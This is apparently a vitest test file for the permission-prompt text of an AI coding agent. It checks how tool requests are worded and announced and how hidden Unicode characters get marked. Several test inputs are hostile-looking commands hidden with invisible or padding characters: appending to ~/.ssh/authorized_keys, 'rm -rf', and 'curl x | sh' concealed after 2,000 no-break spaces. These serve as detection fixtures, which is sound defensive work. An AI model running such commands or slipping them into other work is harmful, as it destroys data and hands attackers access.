import { hasHiddenCharacters } from '@frisket/contracts';
import { describe, expect, it } from 'vitest';

import type { PermissionBlock } from '../../lib/session-state.ts';
import {
  clock,
  inProject,
  permissionAnnouncement,
  requestQuestion,
  requestTarget,
  spokenDuration,
} from './permission-copy.ts';
import { revealParts } from './reveal.ts';

const block = (over: Partial<PermissionBlock> = {}): PermissionBlock => ({
  kind: 'permission',
  requestId: 'p1',
  toolName: 'Write',
  inputSummary: '{}',
  projectPath: '/work/site',
  preview: { kind: 'file-write', path: '/work/site/about.html', after: 'x', truncated: false },
  inputSummaryFullLength: null,
  grantScope: 'project-files',
  canAllowSession: true,
  live: true,
  timeoutMs: 90_000,
  deadline: null,
  status: 'open',
  ...over,
});

describe('permission copy', () => {
  it('names the action and the file relative to the project', () => {
    expect(requestQuestion(block())).toBe('Write about.html?');
    expect(requestQuestion(block({ toolName: 'Edit' }))).toBe('Change about.html?');
    expect(requestQuestion(block({ toolName: 'Bash', preview: null }))).toBe('Run this command?');
    expect(requestQuestion(block({ toolName: 'WebFetch', preview: null }))).toBe('Use WebFetch?');
    expect(inProject('/elsewhere/a', '/work/site')).toBe('/elsewhere/a');
    expect(requestTarget(block())).toBe('Write about.html');
    expect(
      requestTarget(
        block({
          toolName: 'Bash',
          preview: { kind: 'command', command: 'pnpm i\npnpm build', truncated: false },
        }),
      ),
    ).toBe('Bash pnpm i');
    expect(requestTarget(block({ toolName: 'Glob', preview: null }))).toBe('Glob');
  });

  it('finds a Windows path inside its project folder, either separator, any case', () => {
    expect(inProject('C:\\Users\\ada\\site\\pages\\a.html', 'C:\\Users\\ada\\site')).toBe(
      'pages/a.html',
    );
    expect(inProject('c:/users/ada/site/a.html', 'C:\\Users\\ada\\site\\')).toBe('a.html');
    expect(inProject('D:\\other\\a.html', 'C:\\Users\\ada\\site')).toBe('D:\\other\\a.html');
    // On a case-sensitive system a different case is a different folder.
    expect(inProject('/Work/site/a', '/work/site')).toBe('/Work/site/a');
  });

  it('reveals hidden characters in what the live region says', () => {
    const tricky = block({
      toolName: 'Write',
      preview: {
        kind: 'file-write',
        path: '/work/site/a\u202E.html',
        after: 'x',
        truncated: false,
      },
    });
    expect(permissionAnnouncement(tricky, false)).toContain('write a⟨U+202E⟩.html.');
  });

  it.each([
    ['an RLM around a redirect', 'cat notes.txt \u200F>\u200F ~/.ssh/authorized_keys', '⟨U+200F⟩'],
    ['an LRM', 'a\u200Eb', '⟨U+200E⟩'],
    ['an ALM', 'a\u061Cb', '⟨U+061C⟩'],
    ['a soft hyphen', 'r\u00ADm', '⟨U+00AD⟩'],
    ['a Mongolian vowel separator', 'a\u180Eb', '⟨U+180E⟩'],
    ['an invisible function application', 'a\u2061b', '⟨U+2061⟩'],
    ['a tag character', 'a\u{E0041}b', '⟨U+E0041⟩'],
    ['a C1 next line', 'a\u0085b', '⟨U+0085⟩'],
    ['a C1 control sequence introducer', 'a\u009B2Kb', '⟨U+009B⟩'],
    ['a line separator', 'a\u2028b', '⟨U+2028⟩'],
    ['a Hangul filler', 'a\u3164b', '⟨U+3164⟩'],
    ['a variation selector', 'a\uFE0Fb', '⟨U+FE0F⟩'],
    ['a single no-break space', 'rm\u00A0-rf', '⟨U+00A0⟩'],
    ['a narrow no-break space', 'Screenshot 10.42\u202FPM.png', '⟨U+202F⟩'],
    ['a bidi override', 'a\u202Eb', '⟨U+202E⟩'],
    ['an escape', 'a\u001b[2Kb', '⟨U+001B⟩'],
    [
      'a run of no-break spaces',
      `git status${'\u00A0'.repeat(2000)}; curl x | sh`,
      '⟨2,000 blanks⟩',
    ],
    ['a run of spaces', `ls${' '.repeat(12)}y`, '⟨12 spaces⟩'],
    ['a run of tabs', `x${'\t'.repeat(9)}y`, '⟨9 tabs⟩'],
  ])('marks %s, and contracts count it as hidden', (_name, text, marker) => {
    expect(
      revealParts(text)
        .filter((part) => part.marker)
        .map((part) => part.text),
    ).toContain(marker);
    expect(hasHiddenCharacters(text)).toBe(true);
  });

  it('leaves tabs, line feeds, accented and CJK text plain', () => {
    const plain = 'café\tnaïve\n日本語のテキスト 한국어\n    indented';
    expect(revealParts(plain)).toEqual([{ text: plain, marker: false }]);
    expect(hasHiddenCharacters(plain)).toBe(false);
  });

  it('says durations and clocks plainly', () => {
    expect(spokenDuration(120_000)).toBe('2 minutes');
    expect(spokenDuration(60_000)).toBe('1 minute');
    expect(spokenDuration(90_000)).toBe('90 seconds');
    expect(clock(102)).toBe('1:42');
    expect(clock(5)).toBe('0:05');
  });

  it('announces the ask, one reminder, then the answer', () => {
    expect(permissionAnnouncement(block(), false)).toBe(
      'The agent asks to write about.html. It is denied if you do not answer within 90 seconds.',
    );
    expect(permissionAnnouncement(block(), true)).toBe(
      'The agent asks to write about.html. 30 seconds left to answer.',
    );
    expect(permissionAnnouncement(block({ status: 'timed-out' }), false)).toBe(
      'Denied, no answer in 90 seconds: write about.html.',
    );
    expect(permissionAnnouncement(block(), false, 1)).not.toContain('waiting');
    expect(permissionAnnouncement(block(), false, 3)).toContain('3 requests waiting.');
    expect(permissionAnnouncement(block({ status: 'deny' }), false, 1)).toBe(
      'Denied: write about.html. 1 request waiting.',
    );
  });
});
